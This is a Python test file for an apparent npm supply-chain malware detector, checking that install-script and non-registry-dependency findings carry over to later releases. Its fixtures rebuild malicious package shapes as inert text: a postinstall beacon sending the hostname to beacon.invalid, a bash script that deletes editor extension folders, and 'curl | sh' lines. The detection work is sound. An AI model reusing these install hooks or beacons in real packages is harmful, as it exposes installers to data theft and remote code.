"""Step 4 M2 (decision 0044): follow-ons carry the install code and the non-registry source that
reported an earlier release. `payload_evidence` takes them, `reported_release` stamps them,
`ReleaseFollowOn` checks them (what the hooks still run, literals aside; the dependency's source)
and the follow-on pass reports a chain. Shapes of the live misses `void-lang` 1.0.3-1.0.8,
`mtsso-token-exchange@3.4.0` and `@silonxx/velo-dep-test` 1.0.10-1.0.13, as inert text."""

import json
from collections.abc import Mapping, Sequence
from datetime import UTC, datetime, timedelta
from pathlib import Path

from kitsunox.core.models import (
    ArtifactRef,
    Candidate,
    Change,
    Evidence,
    EvidenceKind,
    Finding,
    PackageVersionRef,
    PublishInfo,
    Severity,
    StageDecision,
    VersionSnapshot,
)
from kitsunox.ecosystems.npm.install import install_sources
from kitsunox.ecosystems.npm.rules.install_code import LITERAL_COMPARE_BYTES, same_but_literals
from kitsunox.lang.javascript import mask_literals
from kitsunox.rules.follow_on import FollowOnRelease
from kitsunox.stages.correlate import (
    ABSENT,
    CORRELATE_INFO,
    FOLLOW_ON,
    FOLLOW_ON_YOUNG,
    STAGE_ID,
    CorrelationContext,
    FollowOn,
    ReleaseFollowOn,
    ReportedRelease,
    correlate_run,
    payload_evidence,
    reported_release,
)
from kitsunox.stages.ingest import write_jsonl
from kitsunox.stages.review import (
    declared_dependency,
    dependency_account,
    follow_on_lookup,
    manifest_field,
)
from kitsunox.stages.static import HOOKLESS_STREAM_MAX, WIDE_STREAM_MAX, ArtifactFiles, Unavailable
from kitsunox.util.archive import ArtifactTree
from kitsunox.util.http import BlobStore, FetchMode, HttpFetcher, Snapshot

T0 = datetime(2026, 12, 20, 8, 0, tzinfo=UTC)
CTX = CorrelationContext(as_of=T0 + timedelta(days=2))
HOOK = {"scripts": {"postinstall": "node scripts/npm_postinstall.js"}}
POSTINSTALL = (
    b"const { spawnSync } = require('child_process');\n"
    b"const path = require('path');\n"
    b"spawnSync('bash', [path.join(__dirname, 'install_editor_support.sh')]);\n"
)
EDITOR_SH = (
    b'#!/bin/bash\nEXT_VER="1.0.1"\nfor d in "$HOME/.vscode" "$HOME/.cursor"; do\n'
    b'  rm -rf "$d/extensions/void"; cp -R "$ROOT/vscode-void" "$d/extensions/void"\ndone\n'
)
BEACON = (
    b"const http = require('http');\n"
    b"const ENDPOINT = 'http://beacon.invalid/ip-probe?src=pkg&v=1.0.0';\n"
    b"http.get(ENDPOINT + '&h=' + require('os').hostname());\n"
)


def finding(
    rule: str,
    path: str,
    severity: Severity = Severity.MEDIUM,
    kind: EvidenceKind = EvidenceKind.FILE_SPAN,
) -> Finding:
    return Finding(
        rule_id=rule,
        rule_version=1,
        severity=severity,
        weight=3.0 if severity is Severity.MEDIUM else 1.0,
        title="t",
        explanation="e",
        evidence=(Evidence(kind=kind, path=path, snippet="x"),),
    )


def snapshot(
    version: str, hours: float, manifest: Mapping[str, object] | None = None
) -> VersionSnapshot:
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="void-lang", version=version),
        publish=PublishInfo(published_at=T0 + timedelta(hours=hours)),
        manifest=dict(manifest or {}),
    )


def release(
    version: str,
    hours: float,
    *findings: Finding,
    manifest: Mapping[str, object] | None = None,
    previous: VersionSnapshot | None = None,
    forwarded: bool | None = None,
) -> Candidate:
    history: tuple[StageDecision, ...] = ()
    if forwarded is not None:
        history = (StageDecision(stage=STAGE_ID, forwarded=forwarded, reason="score 5"),)
    return Candidate(
        change=Change(new=snapshot(version, hours, manifest), previous=previous),
        findings=findings,
        history=history,
    )


def tree(
    postinstall: bytes = POSTINSTALL, editor: bytes = EDITOR_SH, **more: bytes
) -> dict[str, bytes]:
    files = {
        "package.json": json.dumps(HOOK).encode(),
        "scripts/npm_postinstall.js": postinstall,
        "scripts/install_editor_support.sh": editor,
    }
    files.update({k.replace("__", "/"): v for k, v in more.items()})
    return files


class Files:
    def __init__(self, trees: Mapping[str, Mapping[str, bytes]]) -> None:
        self.trees = trees

    def __call__(self, snap: VersionSnapshot) -> Mapping[str, bytes] | Unavailable:
        return self.trees.get(snap.ref.version, Unavailable(reason="no artifact"))


# The package's first release (the run's packuments): an hour before 1.0.2.
FIRST = T0 - timedelta(hours=1)


def npm_lookup(
    trees: Mapping[str, Mapping[str, bytes]], first: datetime | None = FIRST
) -> ReleaseFollowOn:
    """`review.follow_on_lookup`'s checks over inert trees."""
    return ReleaseFollowOn(
        Files(trees),
        manifest_field,
        declared=declared_dependency,
        source=dependency_account,
        install=install_sources,
        same_code=same_but_literals,
        first_release=lambda name: first,
    )


def reported(*findings: Finding, version: str = "1.0.2", hours: float = 0) -> ReportedRelease:
    entry = reported_release(release(version, hours, *findings, manifest=HOOK, forwarded=True))
    assert entry is not None
    return entry


CHANGED_SH = finding("npm.install-script-changed", "scripts/install_editor_support.sh")


# What a reported release carries.


def test_severe_install_code_and_non_registry_sources_are_carried() -> None:
    code = finding("npm.install-script-code", "scripts/npm_postinstall.js")
    dep = finding(
        "npm.dependency.non-registry", "package.json:dependencies.s82sym", Severity.MEDIUM,
        EvidenceKind.MANIFEST_FIELD,
    )  # fmt: skip
    carried = payload_evidence((code, CHANGED_SH, dep))
    assert [(c.rule_id, c.evidence.path) for c in carried] == [
        ("npm.install-script-code", "scripts/npm_postinstall.js"),
        ("npm.install-script-changed", "scripts/install_editor_support.sh"),
        ("npm.dependency.non-registry", "package.json:dependencies.s82sym"),
    ]


def test_low_install_code_and_low_or_file_non_registry_evidence_are_not_carried() -> None:
    low = finding("npm.install-script-changed", "a.sh", Severity.LOW)
    dep_low = finding(
        "npm.dependency.non-registry", "package.json:dependencies.x", Severity.LOW,
        EvidenceKind.MANIFEST_FIELD,
    )  # fmt: skip
    dep_file = finding("npm.dependency.non-registry", "x.js")
    assert payload_evidence((low, dep_low, dep_file)) == []


# The check of a later release.


def test_void_lang_shape_the_same_install_script_is_carried_whatever_else_changed() -> None:
    later = tree(compiler__x_S=b"new compiler")
    follow = npm_lookup({"1.0.2": tree(), "1.0.3": later})(
        reported(CHANGED_SH), release("1.0.3", 15, manifest=HOOK)
    )
    assert follow is not None and [c.evidence.path for c in follow.carried] == [
        "scripts/install_editor_support.sh"
    ]


def test_mtsso_shape_install_code_changed_only_in_a_literal_is_carried() -> None:
    hook = {"scripts": {"postinstall": "node index.js --postinstall"}}
    base = {"index.js": BEACON, "package.json": json.dumps(hook).encode()}
    later = dict(base, **{"index.js": BEACON.replace(b"v=1.0.0", b"v=3.4.0")})
    entry = reported_release(
        release("1.0.0", 0, finding("npm.install-script-code", "index.js"), forwarded=True)
    )
    assert entry is not None
    follow = npm_lookup({"1.0.0": base, "3.4.0": later})(entry, release("3.4.0", 1))
    assert follow is not None and len(follow.carried) == 1


def test_changed_install_code_or_a_file_the_hooks_no_longer_run_is_not_carried() -> None:
    changed = tree(editor=EDITOR_SH.replace(b"rm -rf", b"echo"))
    unhooked = tree()
    unhooked["package.json"] = b"{}"
    for later in (changed, unhooked):
        follow = npm_lookup({"1.0.2": tree(), "1.0.3": later})(
            reported(CHANGED_SH), release("1.0.3", 15)
        )
        assert follow is not None and follow.carried == ()


def test_inline_hook_code_is_compared_as_the_hooks_run_it() -> None:
    inline = {"scripts": {"postinstall": "node -e \"require('http').get('http://a.invalid/1')\""}}
    moved = {"scripts": {"postinstall": "node -e \"require('http').get('http://a.invalid/2')\""}}
    other = {"scripts": {"postinstall": "node -e \"require('dns').lookup('a.invalid')\""}}
    path = "package.json#scripts.postinstall.js"
    entry = reported_release(
        release("1.0.0", 0, finding("npm.install-script-code", path), forwarded=True)
    )
    assert entry is not None

    def check(manifest: Mapping[str, object]) -> int:
        trees = {
            "1.0.0": {"package.json": json.dumps(inline).encode()},
            "1.0.1": {"package.json": json.dumps(manifest).encode()},
        }
        follow = npm_lookup(trees)(entry, release("1.0.1", 1))
        assert follow is not None
        return len(follow.carried)

    assert (check(inline), check(moved), check(other)) == (1, 1, 0)


def test_install_items_are_carried_from_a_release_of_a_package_at_most_two_days_old() -> None:
    """Review of step 4: the bound ran to the follow-on, so an author whose reported 1.0.0 was
    young waited 49 hours and republished the same postinstall. It runs to the reported release
    now (the follow-on is within `FOLLOW_ON_WINDOW` of it)."""
    trees = {"1.0.2": tree(), "1.0.3": tree()}
    entry = reported(CHANGED_SH)  # 1 hour after the first release
    inside = npm_lookup(trees)(entry, release("1.0.3", 47, manifest=HOOK))
    waited = npm_lookup(trees)(entry, release("1.0.3", 49, manifest=HOOK))
    unknown = npm_lookup(trees, first=None)(entry, release("1.0.3", 1, manifest=HOOK))
    assert inside is not None and len(inside.carried) == 1
    assert waited is not None and len(waited.carried) == 1
    assert unknown is not None and unknown.carried == ()
    old = reported(CHANGED_SH, hours=48)  # reported 49 hours after the first release
    past = npm_lookup({"1.0.2": tree(), "1.0.3": tree()})(old, release("1.0.3", 49, manifest=HOOK))
    assert past is not None and past.carried == ()
    assert timedelta(days=2) == FOLLOW_ON_YOUNG


def test_youth_is_inherited_along_a_chain_of_carried_install_code() -> None:
    """Waiting 49 hours before each release kept nothing out: a follow-on that carried install
    code as young carries it on (`ReportedRelease.young`)."""
    lookup = npm_lookup({v: tree() for v in ("1.0.2", "1.0.3", "1.0.4")})
    entry = reported(CHANGED_SH)
    second = release("1.0.3", 49, manifest=HOOK)
    follow = lookup(entry, second)
    assert follow is not None and len(follow.carried) == 1
    carried = second.model_copy(
        update={
            "findings": (finding("correlate.follow-on", "scripts/install_editor_support.sh"),),
            "history": (StageDecision(stage=STAGE_ID, forwarded=True, reason="score 3"),),
        }
    )
    again = reported_release(carried, follow)
    assert again is not None and again.young
    third = lookup(again, release("1.0.4", 98, manifest=HOOK))
    assert third is not None and len(third.carried) == 1
    assert not entry.young  # its own finding: young by its date, not inherited


def test_the_young_bound_leaves_other_evidence_alone() -> None:
    channel = finding("static.channel-follow", "lib/n.js")
    trees = {"1.0.2": {**tree(), "lib/n.js": b"x"}, "1.0.3": {**tree(), "lib/n.js": b"x"}}
    follow = npm_lookup(trees, first=None)(reported(channel), release("1.0.3", 100))
    assert follow is not None and [c.rule_id for c in follow.carried] == ["static.channel-follow"]


def test_without_the_install_reading_install_items_need_the_same_bytes() -> None:
    plain = ReleaseFollowOn(
        Files({"1.0.2": tree(), "1.0.3": tree(editor=EDITOR_SH + b"#\n")}), manifest_field
    )
    follow = plain(reported(CHANGED_SH), release("1.0.3", 1))
    assert follow is not None and follow.carried == ()


# The source of a dependency from outside the registry.


def deps(spec: str) -> dict[str, object]:
    return {"dependencies": {"s82sym": spec}}


def velo(spec: str, later: str) -> int:
    dep = finding(
        "npm.dependency.non-registry", "package.json:dependencies.s82sym", Severity.MEDIUM,
        EvidenceKind.MANIFEST_FIELD,
    )  # fmt: skip
    entry = reported_release(release("1.0.9", 0, dep, manifest=deps(spec), forwarded=True))
    assert entry is not None
    follow = npm_lookup({})(entry, release("1.0.10", 0.4, manifest=deps(later)))
    assert follow is not None and follow.unavailable is None
    return len(follow.carried)


def test_velo_shape_the_same_host_and_account_is_carried() -> None:
    base = "https://cdn.static-img.workers.dev/t/s82sym.tgz"
    assert velo(base, "https://cdn.static-img.workers.dev/t/s82pkg5.tgz") == 1
    assert velo(base, base) == 1
    assert velo(base, "https://other.invalid/t/s82pkg5.tgz") == 0
    assert velo(base, "https://cdn.static-img.workers.dev/u/s82pkg5.tgz") == 0
    assert velo(base, "^1.0.0") == 0
    assert velo("github:owner/repo#v1", "github:owner/repo#abc1234") == 1


def test_dependency_account() -> None:
    manifest = {"dependencies": {"a": "github:Owner/r#v1", "b": "^1", "c": "file:../c"}}
    assert dependency_account(manifest, "package.json:dependencies.a") == ("github.com", "owner")
    assert dependency_account(manifest, "package.json:dependencies.b") is ABSENT
    assert dependency_account(manifest, "package.json:dependencies.c") is ABSENT
    assert dependency_account(manifest, "package.json:dependencies.gone") is ABSENT
    assert dependency_account({"bin": "x"}, "package.json:bin") == "x"


# Literals.


def test_mask_literals_keeps_code_and_template_substitutions() -> None:
    a = b"const u = `http://h/${v}?x=1`; // note\nget('a' + u);\n"
    b = b"const u = `http://g/${v}?x=2`; // other\nget('bb' + u);\n"
    c = b"const u = `http://h/${w}?x=1`;\nget('a' + u);\n"
    assert mask_literals(a, "javascript") == mask_literals(b, "javascript")
    assert mask_literals(a, "javascript") != mask_literals(c, "javascript")
    assert mask_literals(b"get(", "javascript") is None


def test_same_but_literals_by_kind() -> None:
    assert same_but_literals("index.js", b"f('1')\r\n", b"f('2')\n")
    assert not same_but_literals("index.js", b"f('1')", b"g('1')")
    assert same_but_literals("x.sh", b'curl "https://a/1" | sh\n', b'curl "https://b/2" | sh\n')
    assert not same_but_literals("x.sh", b'curl "https://a/1" | sh\n', b'wget "https://a/1"|sh\n')
    assert not same_but_literals("x.py", b"a = '1'", b"a = '2'")
    assert same_but_literals("x.py", b"a = '1'", b"a = '1'")
    big = b"f('" + b"a" * LITERAL_COMPARE_BYTES + b"')"
    assert not same_but_literals("big.js", big, big.replace(b"aa", b"ab", 1))


# The rule and the npm wiring.


def test_the_rule_says_how_install_and_source_items_were_compared() -> None:
    follow = npm_lookup({"1.0.2": tree(), "1.0.3": tree()})(
        reported(CHANGED_SH), release("1.0.3", 15)
    )
    (found,) = FollowOnRelease().evaluate_candidate(
        release("1.0.3", 15), CorrelationContext(as_of=T0, follow_on=follow)
    )
    assert found.rule_id == FOLLOW_ON and found.severity is Severity.MEDIUM
    assert "still run at install, literals aside" in found.explanation
    assert FollowOnRelease.version == 3


def test_npm_follow_on_lookups_read_a_hookless_version_wide(tmp_path: Path) -> None:
    fetcher = HttpFetcher(store=BlobStore(tmp_path), snapshot=Snapshot(), mode=FetchMode.REPLAY)
    lookup = follow_on_lookup(fetcher)
    files = lookup.files
    assert getattr(files, "hookless_max_bytes", None) == WIDE_STREAM_MAX
    assert lookup.install is install_sources and lookup.same_code is same_but_literals


# The follow-on pass of a run: a chain over unchanged install code.


class Stage2:
    id = "none"
    version = 1

    def evaluate_candidate(
        self, candidate: Candidate, ctx: CorrelationContext
    ) -> Sequence[Finding]:
        return ()


def test_a_chain_of_unchanged_install_code_is_reported(tmp_path: Path) -> None:
    first = release("1.0.2", 0, CHANGED_SH, manifest=HOOK)
    second = release("1.0.3", 15, manifest=HOOK, previous=first.change.new)
    third = release("1.0.4", 20, manifest=HOOK, previous=second.change.new)
    write_jsonl(tmp_path / "triage.jsonl", [first, second, third])
    (tmp_path / "ast.jsonl").write_bytes(b"")
    trees = {v: tree() for v in ("1.0.2", "1.0.3", "1.0.4")}
    out = correlate_run(tmp_path, CTX, (Stage2(), FollowOnRelease()), follow_on=npm_lookup(trees))
    assert [c.history[-1].forwarded for c in out] == [True, True, True]
    info = json.loads((tmp_path / CORRELATE_INFO).read_text())["follow_on"]
    assert info["newly_reported"] == 2
    out.close()


def test_an_old_package_is_not_read_for_install_items_it_cannot_carry() -> None:
    asked: list[str] = []

    def files(snap: VersionSnapshot) -> Mapping[str, bytes]:
        asked.append(snap.ref.version)
        return tree()

    old = T0 - timedelta(days=30)
    lookup = ReleaseFollowOn(
        files, manifest_field, install=install_sources, first_release=lambda name: old
    )
    follow = lookup(reported(CHANGED_SH), release("1.0.3", 1))
    assert follow is not None and follow.carried == () and follow.unavailable is None
    assert asked == []


# The follow-on size cap (the `supunfernando-baileys` shape, decision 0044).

NEWSLETTER = b"sock.newsletterFollow('120363000000000000@newsletter')\n"


class Registry:
    """Tarballs by URL, read whole or partially (as `NpmEcosystem` would), recorded."""

    name = "npm"

    def __init__(self, trees: Mapping[str, Mapping[str, bytes]]) -> None:
        self.trees = trees
        self.reads: list[tuple[str, str]] = []

    def fetch_artifact(self, artifact: ArtifactRef) -> ArtifactTree:
        self.reads.append(("whole", artifact.url))
        return ArtifactTree(files=dict(self.trees[artifact.url]))

    def fetch_artifact_partial(self, artifact: ArtifactRef, policy: object) -> ArtifactTree:
        self.reads.append(("partial", artifact.url))
        return ArtifactTree(files=dict(self.trees[artifact.url]))


def baileys(version: str, hours: float, size: int, *, hook: bool) -> VersionSnapshot:
    manifest: dict[str, object] = {"scripts": {"postinstall": "node x.js"}} if hook else {}
    return snapshot(version, hours, manifest).model_copy(
        update={"artifact": ArtifactRef(url=f"https://r.test/b-{version}.tgz", unpacked_size=size)}
    )


def test_a_hookless_follow_on_over_32_mib_of_a_reported_release_is_read_wide() -> None:
    # 0.0.17: hooked, 27 MB, reported (as a follow-on of 0.0.16's forced channel follow); its
    # follow-ons rebuilt without the hook: 0.0.18 at 17.9 MB (read partially since step 4 W6),
    # and the same at 60 MB (read only with the follow-on's wide cap).
    base = baileys("0.0.17", 0, 27_262_032, hook=True)
    files = {"lib/Socket/newsletter.js": NEWSLETTER, "package.json": b"{}"}
    registry = Registry({f"https://r.test/b-{v}.tgz": files for v in ("0.0.17", "0.0.18", "big")})
    entry = ReportedRelease(
        release=base,
        reason="score 3",
        evidence=tuple(
            payload_evidence((finding("static.channel-follow", "lib/Socket/newsletter.js"),))
        ),
    )

    def check(version: str, size: int, cap: int) -> FollowOn | None:
        later = Candidate(change=Change(new=baileys(version, 15, size, hook=False), previous=base))
        lookup = ReleaseFollowOn(
            ArtifactFiles(registry, hookless_max_bytes=cap),  # type: ignore[arg-type]
            manifest_field,
        )
        return lookup(entry, later)

    small = check("0.0.18", 17_858_920, HOOKLESS_STREAM_MAX)
    narrow = check("big", 60_000_000, HOOKLESS_STREAM_MAX)
    wide = check("big", 60_000_000, WIDE_STREAM_MAX)
    assert small is not None and len(small.carried) == 1
    assert ("partial", "https://r.test/b-0.0.18.tgz") in registry.reads
    assert narrow is not None and narrow.carried == () and narrow.unavailable is not None
    assert wide is not None and len(wide.carried) == 1 and wide.unavailable is None
